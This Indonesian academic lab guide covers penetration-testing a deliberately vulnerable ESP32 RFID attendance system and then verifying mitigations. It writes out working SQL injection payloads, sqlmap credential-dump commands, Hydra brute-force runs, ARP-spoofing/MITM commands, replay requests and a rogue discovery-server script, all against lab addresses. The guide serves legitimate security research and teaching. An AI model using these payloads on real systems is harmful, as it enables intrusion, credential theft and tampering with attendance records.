# Panduan Penelitian: Analisis Kerentanan dan Mitigasi Keamanan
# pada Sistem Absensi RFID Berbasis ESP32
### (SQL Injection, Brute Force, dan ARP Spoofing/MITM)

> **Catatan etika & legal**: Seluruh prosedur pada dokumen ini **hanya boleh
> dijalankan terhadap sistem milik sendiri**, di **jaringan lab tertutup**
> (isolated LAN/VLAN, bukan jaringan kampus/kantor yang dipakai bersama,
> dan bukan jaringan yang terhubung ke internet publik). Menjalankan
> teknik yang sama terhadap sistem milik pihak lain tanpa izin tertulis
> adalah tindak pidana (UU ITE Pasal 30 & 32). Dokumen ini disusun untuk
> kebutuhan tugas akhir/skripsi/paper akademik.

---

## 0. Peta Dokumen

| Paket | Isi | Status Keamanan |
|---|---|---|
| `absen_rfid_rentan.zip` | Dashboard + endpoint ESP32 | **Sengaja rentan** (baseline) |
| `absen_rfid_aman.zip` (sudah Anda miliki) | Dashboard + endpoint ESP32 | **Hardened** (hasil mitigasi) |
| Dokumen ini | Prosedur eksperimen lengkap | Kali Linux sebagai penyerang |

Alur kerja dokumen ini mengikuti struktur bab penelitian: Rumusan Masalah →
Tujuan Penelitian → Metodologi → Implementasi Serangan (baseline) →
Implementasi Mitigasi → Pengujian Ulang → Analisis Hasil → Kesimpulan.
Setiap sub-bab eksperimen punya **slot screenshot** (`📸 [SCREENSHOT #]`)
yang tinggal Anda isi saat praktik, sehingga alur laporan tetap konsisten
dari rumusan masalah sampai kesimpulan.

---

## 1. Latar Belakang (ringkas)

Sistem absensi berbasis RFID + ESP32 umum digunakan di sekolah/kampus/
kantor karena murah dan mudah diimplementasikan. Namun implementasi yang
umum ditemui di lapangan (dan di banyak tutorial/project awam) biasanya:

- Menyusun query SQL dengan penggabungan string (concat), bukan prepared
  statement.
- Tidak membatasi jumlah percobaan login/akses API (tanpa rate limiting).
- Mengirim data antara ESP32 dan server melalui HTTP biasa tanpa enkripsi
  dan tanpa tanda tangan digital, sehingga rentan disadap di jaringan LAN.

Ketiga kebiasaan ini membuka tiga celah keamanan yang jadi fokus penelitian:
**SQL Injection**, **Brute Force**, dan **ARP Spoofing/MITM**.

## 2. Rumusan Masalah

Berdasarkan baseline (`absen_rfid_rentan.zip`) yang sengaja dibuat sesuai
kondisi umum di lapangan, dirumuskan masalah sebagai berikut:

1. Bagaimana celah SQL Injection pada form login dan parameter `uid`
   endpoint API dapat dieksploitasi untuk melewati autentikasi dan
   mengambil/mengubah data pada sistem absensi RFID berbasis ESP32?
2. Bagaimana ketiadaan mekanisme pembatasan percobaan (rate limiting)
   membuat login dashboard dan API key statis rentan terhadap serangan
   *brute force*?
3. Bagaimana komunikasi HTTP polos antara perangkat ESP32 dan server dapat
   disadap dan dimanipulasi melalui teknik ARP Spoofing (*Man-in-the-
   Middle*) dalam satu jaringan LAN?
4. Sejauh mana penerapan prepared statement, *hashing* password, rate
   limiting atomik, HTTPS, HMAC, dan nonce anti-replay efektif menutup
   ketiga celah tersebut tanpa mengubah fungsi utama sistem?

## 3. Tujuan Penelitian

1. Mengimplementasikan dan membuktikan tiga skenario serangan (SQL
   Injection, Brute Force, ARP Spoofing/MITM) pada sistem absensi RFID
   berbasis ESP32 yang belum memiliki mekanisme keamanan (baseline).
2. Merancang dan menerapkan mitigasi untuk masing-masing celah: prepared
   statement + validasi whitelist (SQLi), rate limiting atomik + hashing
   password + HMAC device secret (brute force), HTTPS + HMAC + nonce
   anti-replay (ARP Spoofing/MITM).
3. Menguji ulang ketiga skenario serangan yang sama terhadap sistem yang
   telah dimitigasi untuk membuktikan efektivitas mitigasi.
4. Menyusun rekomendasi preventif tambahan pada level infrastruktur
   jaringan (VLAN, Dynamic ARP Inspection, sertifikat pinning, rotasi
   secret) sebagai lapisan pertahanan di luar kode aplikasi.

## 4. Batasan Masalah

- Pengujian dilakukan di jaringan LAN tertutup (lab), bukan jaringan
  produksi atau publik.
- Fokus pada tiga jenis serangan: SQL Injection, Brute Force, ARP
  Spoofing/MITM — tidak membahas jenis serangan lain (DDoS besar, firmware
  reverse engineering, dsb).
- Alat penyerang menggunakan distribusi Kali Linux dengan tools standar
  (`sqlmap`, `Hydra`, `arpspoof`/`bettercap`, `Wireshark`).
- Perangkat target: server web (PHP + MySQL/MariaDB) dan 1 unit ESP32 +
  RFID RC522 sebagai client.

## 5. Metodologi Penelitian

Mengadaptasi pendekatan *Penetration Testing Execution Standard* (PTES)
yang disederhanakan menjadi 5 tahap:

```mermaid
flowchart LR
  A["Tahap 1\nPersiapan & Deploy\nBaseline (rentan)"] --> B["Tahap 2\nEksploitasi\n(SQLi, Brute Force,\nARP Spoofing)"]
  B --> C["Tahap 3\nImplementasi\nMitigasi (aman)"]
  C --> D["Tahap 4\nPengujian Ulang\n(serangan sama)"]
  D --> E["Tahap 5\nAnalisis &\nKesimpulan"]
```

## 6. Lingkungan & Topologi Pengujian

| Peran | Perangkat | IP Contoh |
|---|---|---|
| Server (target) | PC/VM — XAMPP/LAMP, PHP ≥ 8.0, MySQL/MariaDB | `192.168.56.10` |
| Client IoT | ESP32 + RFID RC522 | `192.168.56.20` |
| Penyerang | Kali Linux (VM/bare metal) | `192.168.56.30` |
| Admin/korban (login dashboard) | PC/VM browser | `192.168.56.40` |

Semua perangkat berada dalam **satu subnet/segmen L2 yang sama** (syarat
ARP Spoofing bisa berjalan — ARP tidak melewati router/gateway berbeda
subnet). Disarankan memakai hypervisor (VirtualBox/VMware) dengan mode
*Host-only* atau *Internal Network* agar benar-benar terisolasi dari
jaringan nyata.

```mermaid
flowchart TD
  K["Kali Linux\n(Penyerang)\n192.168.56.30"]
  S["Server Absensi\n(PHP+MySQL)\n192.168.56.10"]
  E["ESP32 + RC522\n192.168.56.20"]
  A["PC Admin\n(Browser)\n192.168.56.40"]
  SW[("Switch/Hub\nSegmen LAN sama")]
  K --- SW
  S --- SW
  E --- SW
  A --- SW
```

📸 **[SCREENSHOT 1]** — Topologi nyata di lab (hasil `ifconfig`/`ip a` tiap
perangkat yang membuktikan satu subnet).

---

# TAHAP 1 — Persiapan & Deploy Baseline (Sistem Rentan)

## 1.1 Deploy sistem baseline

Di server (`192.168.56.10`), gunakan isi `absen_rfid_rentan.zip`:

```bash
# Import skema database
mysql -u root -p < schema.sql

# Salin ke document root (contoh XAMPP di Linux)
sudo cp -r absen_rfid_rentan /opt/lampp/htdocs/
sudo /opt/lampp/lampp start
```

Akses `http://192.168.56.10/absen_rfid_rentan/` dari PC Admin, pastikan
halaman login dan dashboard tampil normal dengan akun default
`admin` / `admin123`.

📸 **[SCREENSHOT 2]** — Dashboard baseline berhasil diakses & login normal.

## 1.2 Compile & upload firmware ESP32 (opsional, jika hardware tersedia)

Di Arduino IDE:

1. Install board **ESP32** (Boards Manager) dan library **MFRC522**.
2. Buka `firmware/absensi_esp32_rentan/absensi_esp32_rentan.ino`.
3. Sesuaikan `WIFI_SSID`, `WIFI_PASS`, `SERVER_URL` (arahkan ke
   `http://192.168.56.10/absen_rfid_rentan/api.php`).
4. **Sketch → Verify/Compile**, lalu **Upload** ke board.
5. Buka *Serial Monitor* (115200 baud) untuk memastikan ESP32 terhubung
   WiFi dan berhasil mengirim data saat kartu RFID ditempelkan.

📸 **[SCREENSHOT 3]** — Hasil compile sukses (`Sketch uses ... bytes`) dan
log Serial Monitor menunjukkan UID terbaca + balasan server `MASUK|...`.

> Jika tidak punya hardware ESP32/RC522 fisik, skenario SQLi & Brute Force
> tetap bisa 100% didemonstrasikan lewat `index.php`/`api.php` langsung
> dari Kali Linux (lihat Tahap 2), dan skenario ARP Spoofing bisa
> disimulasikan dengan `curl` yang meniru request ESP32 ke `api.php`.

---

# TAHAP 2 — Eksploitasi dari Kali Linux

## 2.1 Reconnaissance singkat

```bash
# Pastikan target terlihat & cari port terbuka
nmap -sV 192.168.56.10

# Lihat halaman & parameter yang tersedia
whatweb http://192.168.56.10/absen_rfid_rentan/
```

📸 **[SCREENSHOT 4]** — Hasil `nmap` menunjukkan port 80 (dan 3306 jika
MySQL ter-expose) terbuka di server target.

## 2.2 Skenario A — SQL Injection

### A.1 Manual: bypass login

Di form login (`index.php`), coba payload pada kolom **Username**
(password boleh diisi bebas):

```
admin' -- 
```

atau pada kedua kolom:

```
Username: ' OR '1'='1
Password: ' OR '1'='1
```

Query yang tereksekusi di server (karena disusun dengan *string concat*,
lihat komentar `// KERENTANAN SQLi` di `index.php`) menjadi:

```sql
SELECT * FROM admin WHERE username = '' OR '1'='1' AND password = '' OR '1'='1'
```

→ selalu bernilai *true*, login berhasil tanpa tahu kredensial asli.

📸 **[SCREENSHOT 5]** — Form login diisi payload di atas, hasil: masuk ke
dashboard tanpa kredensial valid.

### A.2 Otomatis dengan `sqlmap`

```bash
# Deteksi & eksploitasi parameter login (metode POST)
sqlmap -u "http://192.168.56.10/absen_rfid_rentan/index.php" \
  --data="user=admin&pass=admin&login=1" \
  --batch --level=3 --risk=2

# Dump isi tabel admin (username + password plaintext)
sqlmap -u "http://192.168.56.10/absen_rfid_rentan/index.php" \
  --data="user=admin&pass=admin&login=1" \
  -D rfid_absen_rentan -T admin --dump --batch
```

📸 **[SCREENSHOT 6]** — Output `sqlmap` mengonfirmasi parameter `user`
rentan (`boolean-based blind`, `UNION query`, dll).

📸 **[SCREENSHOT 7]** — Hasil `--dump` menampilkan isi tabel `admin`
(username & password plaintext) berhasil diambil.

### A.3 SQL Injection via parameter `uid` di `api.php`

Endpoint ESP32 juga rentan karena `uid` di-concat langsung ke query
(lihat `api.php`):

```bash
curl "http://192.168.56.10/absen_rfid_rentan/api.php" \
  --data "uid=ABCD1234' UNION SELECT username,password FROM admin-- -&api_key=1234"
```

```bash
sqlmap -u "http://192.168.56.10/absen_rfid_rentan/api.php" \
  --data="uid=ABCD1234&api_key=1234" -p uid --batch --dbms=mysql
```

📸 **[SCREENSHOT 8]** — Respons `curl`/`sqlmap` menampilkan data tabel
`admin` yang bocor lewat parameter `uid`.

## 2.3 Skenario B — Brute Force

### B.1 Brute force login dashboard dengan Hydra

Siapkan wordlist sederhana (atau pakai `rockyou.txt` bawaan Kali):

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  192.168.56.10 http-post-form \
  "/absen_rfid_rentan/index.php:user=^USER^&pass=^PASS^&login=1:Username atau password salah" \
  -t 16 -V
```

Karena **tidak ada rate limiting/lockout** di baseline, Hydra bisa mencoba
ribuan kombinasi tanpa pernah diblokir.

📸 **[SCREENSHOT 9]** — Hydra menemukan kredensial valid (`admin:admin123`)
dalam waktu singkat, tanpa terkena blokir.

### B.2 Brute force `api_key` statis di `api.php`

```bash
for key in 0000 0001 0002 1234 9999 admin; do
  echo -n "key=$key -> "
  curl -s "http://192.168.56.10/absen_rfid_rentan/api.php" \
    --data "uid=AABBCCDD&api_key=$key"
  echo
done
```

Atau otomatis dengan Hydra modul `http-post-form` ke `api.php` dengan
daftar 0000–9999 (karena `API_KEY` baseline hanya 4 digit, ruang tebak
sangat kecil).

📸 **[SCREENSHOT 10]** — `api_key` yang benar (`1234`) ditemukan dalam
hitungan detik.

## 2.4 Skenario C — ARP Spoofing / MITM

### C.1 Aktifkan IP forwarding & jalankan ARP spoofing

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Racuni tabel ARP ESP32 (korban) agar mengira Kali = server,
# dan racuni server agar mengira Kali = ESP32 (man-in-the-middle dua arah)
sudo arpspoof -i eth0 -t 192.168.56.20 192.168.56.10
# (di terminal terpisah)
sudo arpspoof -i eth0 -t 192.168.56.10 192.168.56.20
```

Alternatif yang lebih mudah dibaca untuk laporan: **Bettercap**

```bash
sudo bettercap -iface eth0
# di dalam bettercap:
set arp.spoof.targets 192.168.56.10,192.168.56.20
arp.spoof on
net.sniff on
```

📸 **[SCREENSHOT 11]** — Tabel ARP di ESP32/PC korban (`arp -a`) menunjukkan
MAC address Kali Linux tercatat sebagai MAC server (bukti spoofing berhasil).

### C.2 Sadap (sniff) trafik dengan Wireshark

```bash
sudo wireshark -i eth0 -f "tcp port 80"
```

Filter tampilan: `http.request.method == "POST"`. Karena baseline
mengirim `uid` dan `api_key` sebagai **HTTP plaintext tanpa enkripsi**,
isi request ESP32 → server akan terlihat jelas apa adanya.

📸 **[SCREENSHOT 12]** — Paket HTTP POST ke `api.php` tertangkap di
Wireshark, menampilkan `uid=...&api_key=1234` secara polos (tidak terenkripsi).

### C.3 Replay (putar ulang) data yang disadap

Karena **tidak ada nonce/timestamp/tanda tangan** di baseline, data yang
disadap bisa dipakai ulang kapan saja:

```bash
curl "http://192.168.56.10/absen_rfid_rentan/api.php" \
  --data "uid=AABBCCDD&api_key=1234"
```

→ server tetap memproses sebagai absensi sah, padahal ini bukan request
asli dari ESP32, melainkan hasil putar ulang data sadapan.

📸 **[SCREENSHOT 13]** — Request replay dari Kali Linux (bukan dari
ESP32) tetap diterima server dan tercatat sebagai absensi baru.

### C.4 Rogue Discovery Server (varian MITM tanpa perlu ARP Spoofing)

Baseline ESP32 mencari IP server lewat UDP broadcast `FIND_RFID_SERVER`
(lihat `server_discovery.py`) dan **mempercayai begitu saja balasan
pertama** yang datang, tanpa tanda tangan apa pun. Kali Linux cukup
menjalankan *listener* serupa yang membalas lebih cepat dengan IP milik
Kali sendiri:

```python
# rogue_discovery.py — dijalankan di Kali Linux, pada subnet yang sama
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 4210))
print("Rogue discovery aktif, menunggu ESP32...")
while True:
    data, addr = s.recvfrom(1024)
    if data.decode(errors="ignore").strip() == "FIND_RFID_SERVER":
        resp = "RFID_SERVER|192.168.56.30|80"   # arahkan ke IP Kali Linux
        s.sendto(resp.encode(), (addr[0], 4211))
        print("ESP32 dibelokkan ke server palsu:", addr[0])
```

Jalankan juga server palsu sederhana di Kali pada port 80 (mis.
`python3 -m http.server 80` atau skrip PHP tiruan `api.php` yang mencatat
`uid`+`api_key` yang masuk) untuk membuktikan ESP32 benar-benar terkoneksi
ke server penyerang, bukan server asli — **tanpa perlu menjalankan
`arpspoof`/`bettercap` sama sekali**, karena ESP32 memang tidak memverifikasi
siapa yang membalas permintaan discovery.

📸 **[SCREENSHOT 11b]** — Serial Monitor ESP32 menunjukkan
`Server ditemukan (TIDAK diverifikasi): 192.168.56.30:80` (IP Kali, bukan
IP server asli), dan log listener Kali menunjukkan `api_key`/`uid` yang
berhasil ditangkap dari request ESP32 yang terlanjur dibelokkan.

> **Mitigasi**: paket `absen_rfid_aman` memakai `server_discovery.py`
> versi hardened yang menandatangani tiap balasan dengan HMAC-SHA256
> terikat ke nonce milik ESP32 — balasan dari `rogue_discovery.py` di atas
> akan ditolak firmware karena tanda tangannya tidak cocok (lihat Tahap 4.4).

### C.5 (Opsional) Memalsukan respons ke ESP32

Dengan `bettercap` + modul `http.proxy` (atau `ettercap` + filter), Kali
bisa membalas request ESP32 dengan data palsu sebelum balasan asli server
sampai — karena firmware baseline **tidak memverifikasi tanda tangan
respons**, LCD ESP32 akan menampilkan apa pun yang dikirim penyerang.

📸 **[SCREENSHOT 14]** — LCD/Serial Monitor ESP32 menampilkan data palsu
hasil suntikan MITM (mis. nama pengguna yang tidak sesuai kartu yang di-tap).

---

# TAHAP 3 — Implementasi Mitigasi

Pindah ke paket **`absen_rfid_aman.zip`** (sudah Anda siapkan). Ikuti
langkah **"Menjalankan"** pada `README.md` paket tersebut:

```bash
mysql -u root -p < schema.sql
cp secrets.example.php secrets.php   # isi DB_PASS, ADMIN_PASS_HASH, DEVICES
```

Ringkasan pemetaan mitigasi terhadap tiap kerentanan baseline (detail
lengkap ada di `README.md` paket `absen_rfid_aman`):

| Kerentanan Baseline | Mitigasi di `absen_rfid_aman` |
|---|---|
| Query SQL via string concat | `PDO::prepare()` + `PDO::ATTR_EMULATE_PREPARES=false`, validasi whitelist (`uidValid`, `inputTeks`, dst.) |
| Password plaintext `==` | `password_hash()` / `password_verify()` |
| Tanpa rate limit | `rlPakai()` — rate limit atomik `SELECT...FOR UPDATE`, lockout berlipat ganda |
| API key statis pendek | HMAC-SHA256 per perangkat (`DEVICES`), secret 256-bit |
| HTTP polos | `paksaHttps()` — HTTPS wajib |
| Tanpa anti-replay | Nonce sekali pakai (`nonce_dipakai`, UNIQUE) + jendela waktu (`TOLERANSI_WAKTU`) |
| Respons tidak ditandatangani | Respons API ikut ditandatangani, terikat ke nonce request |
| Error asli ke client | `set_exception_handler` + pesan generik |

📸 **[SCREENSHOT 15]** — Dashboard `absen_rfid_aman` berhasil diakses,
menu **Log Keamanan** terlihat di navigasi.

---

# TAHAP 4 — Pengujian Ulang (Serangan yang Sama terhadap Sistem Aman)

Ulangi **persis** langkah di Tahap 2, kali ini target `absen_rfid_aman`.

## 4.1 Ulangi SQL Injection

```bash
sqlmap -u "http://192.168.56.10/absen_rfid_aman/index.php" \
  --data="user=admin&pass=admin&login=1&csrf=<token-dari-form>" \
  --batch --level=3 --risk=2
```

Hasil yang diharapkan: `sqlmap` **tidak menemukan parameter yang rentan**
(karena prepared statement + validasi whitelist), dan percobaan payload
`' OR '1'='1` di form login **gagal login** seperti biasa.

📸 **[SCREENSHOT 16]** — Output `sqlmap` menyatakan parameter tidak rentan
(`all tested parameters do not appear to be injectable`).

📸 **[SCREENSHOT 17]** — Payload SQLi manual di form login tetap menampilkan
pesan "Username atau password salah".

## 4.2 Ulangi Brute Force

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  192.168.56.10 http-post-form \
  "/absen_rfid_aman/index.php:user=^USER^&pass=^PASS^&login=1&csrf=TOKEN:Username atau password salah" \
  -t 16 -V
```

Catatan: form `absen_rfid_aman` memakai **CSRF token** sehingga Hydra perlu
di-skrip khusus untuk mengambil token baru tiap percobaan — ini sendiri
sudah menjadi lapisan hambatan tambahan. Dengan atau tanpa CSRF, setelah
`LOGIN_MAKS_IP` (5 percobaan/5 menit) terlampaui, server akan merespons
`Terlalu banyak percobaan gagal. Coba lagi dalam ... detik.`

📸 **[SCREENSHOT 18]** — Hydra/`curl` berturut-turut menerima pesan
lockout setelah beberapa kali percobaan gagal.

📸 **[SCREENSHOT 19]** — Halaman **Log Keamanan** di dashboard mencatat
kejadian `login_terkunci` / `login_gagal` sebagai bukti deteksi.

## 4.3 Ulangi ARP Spoofing / MITM

```bash
sudo bettercap -iface eth0
# set arp.spoof.targets ...; arp.spoof on; net.sniff on
```

Karena trafik sudah **HTTPS**, isi paket yang tertangkap Wireshark hanya
berupa *TLS Application Data* terenkripsi, bukan plaintext `uid`/`sig`.

📸 **[SCREENSHOT 20]** — Wireshark hanya menampilkan `Application Data`
(TLS) untuk trafik ke `api.php`, bukan `uid=...` polos seperti di baseline.

Jika dipaksa mengirim ulang (replay) request lama yang pernah tertangkap
sebelum HTTPS aktif (atau via proxy MITM bersertifikat tidak sah):

```bash
curl -k "https://192.168.56.10/absen_rfid_aman/api.php" \
  --data "dev=ESP32-01&uid=AABBCCDD&ts=<timestamp-lama>&nonce=<nonce-lama>&sig=<sig-lama>"
```

Hasil yang diharapkan: `ERR|Ditolak|` (ditolak karena `nonce` sudah
tercatat di tabel `nonce_dipakai` dan/atau `ts` di luar `TOLERANSI_WAKTU`).

📸 **[SCREENSHOT 21]** — Response server menolak request replay
(`409` / `ERR|Ditolak|`), dan tercatat sebagai `api_replay` di Log Keamanan.

## 4.4 Ulangi Rogue Discovery Server

Jalankan `server_discovery.py` versi hardened (dari `absen_rfid_aman`) di
server asli, lalu jalankan `rogue_discovery.py` (Tahap 2.4, C.4) yang sama
di Kali Linux. Karena firmware hardened memverifikasi HMAC pada tiap
balasan discovery (lihat komentar `pisahBar(...)` dan pengecekan tanda
tangan di `absensi_esp32.ino`), balasan dari `rogue_discovery.py` (yang
tidak tahu `DEVICE_SECRET`) akan **diabaikan**, dan ESP32 tetap menunggu
balasan sah dari server asli.

📸 **[SCREENSHOT 21b]** — Serial Monitor ESP32 menampilkan
`"Discovery: tanda tangan salah (kemungkinan server palsu) - diabaikan"`
saat menerima balasan dari `rogue_discovery.py`, lalu tetap berhasil
terkoneksi ke server asli begitu balasan sah diterima.

---

# TAHAP 5 — Analisis Hasil

## 5.1 Tabel perbandingan (isi dengan data nyata dari eksperimen Anda)

| Skenario | Baseline (`absen_rfid_rentan`) | Setelah Mitigasi (`absen_rfid_aman`) |
|---|---|---|
| SQL Injection (login) | ✅ Berhasil bypass (`sqlmap`/manual) | ❌ Ditolak, tidak ada parameter rentan |
| SQL Injection (`uid` di API) | ✅ Data tabel `admin` bocor | ❌ Request ditolak (`uidValid()` + prepared statement) |
| Brute Force login | ✅ Hydra menemukan password dalam `_____` detik | ❌ Terkunci setelah 5 percobaan/5 menit |
| Brute Force `api_key` | ✅ Ditemukan dalam `_____` detik (4 digit) | ❌ HMAC 256-bit, ruang tebak praktis tak terjangkau |
| ARP Spoofing (sniff) | ✅ `uid`+`api_key` terbaca polos di Wireshark | ❌ Hanya TLS Application Data terenkripsi |
| ARP Spoofing (replay) | ✅ Request lama diterima ulang | ❌ Ditolak (`nonce` + jendela waktu) |
| Rogue Discovery Server | ✅ ESP32 dibelokkan ke IP palsu tanpa ARP Spoofing | ❌ Balasan tanpa HMAC valid diabaikan firmware |

## 5.2 Panduan menulis Bab Hasil & Pembahasan

Gunakan tabel di atas sebagai dasar narasi: untuk tiap baris, jelaskan
(a) bagaimana serangan dilakukan (rujuk ke screenshot Tahap 2), (b)
mengapa berhasil (rujuk kode `// KERENTANAN ...` di baseline), (c)
mitigasi apa yang diterapkan (rujuk `README.md` `absen_rfid_aman`), dan
(d) bukti mitigasi berhasil (rujuk screenshot Tahap 4). Struktur ini
membuat alur rumusan masalah → tujuan → hasil tetap konsisten.

## 5.3 Preventif tambahan (infrastruktur, di luar kode)

Sudah dicatat di `README.md` paket `absen_rfid_aman`, dapat ditulis ulang
di bab Saran/Rekomendasi:

- *Certificate pinning* di firmware (`setCACert`) agar ESP32 hanya
  mempercayai sertifikat server yang sah.
- *Dynamic ARP Inspection* (DAI) + VLAN terpisah untuk perangkat IoT pada
  switch terkelola (mencegah ARP Spoofing di level jaringan, bukan hanya
  di level aplikasi).
- Rotasi `DEVICE_SECRET` berkala, serta Flash Encryption + Secure Boot
  pada ESP32 agar secret tidak dapat diekstrak dari firmware fisik.

---

## 6. Kesimpulan & Saran (kerangka)

1. Baseline sistem absensi RFID terbukti rentan terhadap SQL Injection,
   Brute Force, dan ARP Spoofing/MITM karena ketiadaan prepared statement,
   rate limiting, dan enkripsi/tanda tangan komunikasi.
2. Penerapan prepared statement + validasi whitelist, rate limiting
   atomik + hashing password + HMAC, serta HTTPS + nonce anti-replay
   terbukti efektif menutup ketiga celah tersebut tanpa mengubah fungsi
   inti sistem (isi kesimpulan sesuai data eksperimen Anda).
3. Saran: audit berkala, pembaruan dependency, serta kombinasi mitigasi
   level aplikasi dengan preventif level infrastruktur jaringan.

## 7. Daftar Pustaka (lengkapi sesuai sitasi yang dipakai)

- OWASP Top 10 — SQL Injection, Broken Authentication.
- Dokumentasi resmi `sqlmap`, `Hydra` (THC), `Bettercap`, `Wireshark`.
- PHP Manual — PDO Prepared Statements, `password_hash()`.
- RFC 2104 — HMAC: Keyed-Hashing for Message Authentication.

## 8. Lampiran — Checklist Screenshot

- [ ] 1. Topologi/IP tiap perangkat satu subnet
- [ ] 2. Dashboard baseline berhasil diakses
- [ ] 3. Compile & Serial Monitor firmware ESP32
- [ ] 4. Hasil `nmap`/`whatweb`
- [ ] 5. Bypass login manual (`' OR '1'='1`)
- [ ] 6. `sqlmap` mendeteksi parameter rentan
- [ ] 7. `sqlmap --dump` tabel `admin`
- [ ] 8. SQLi via parameter `uid` di `api.php`
- [ ] 9. Hydra menemukan password login
- [ ] 10. Brute force `api_key` ditemukan
- [ ] 11. Tabel ARP korban teracuni (`arp -a`)
- [ ] 12. Wireshark menangkap `uid`+`api_key` polos
- [ ] 13. Replay request berhasil diterima server
- [ ] 11b. Rogue discovery membelokkan ESP32 ke IP Kali Linux
- [ ] 14. (Opsional) Respons palsu tampil di ESP32
- [ ] 15. Dashboard `absen_rfid_aman` + menu Log Keamanan
- [ ] 16. `sqlmap` gagal pada sistem aman
- [ ] 17. Bypass manual gagal pada sistem aman
- [ ] 18. Lockout brute force aktif pada sistem aman
- [ ] 19. Log Keamanan mencatat percobaan gagal/lockout
- [ ] 20. Wireshark hanya menangkap TLS Application Data
- [ ] 21. Replay request ditolak (`ERR|Ditolak|` / `api_replay`)
- [ ] 21b. Rogue discovery palsu ditolak firmware hardened (tanda tangan salah)
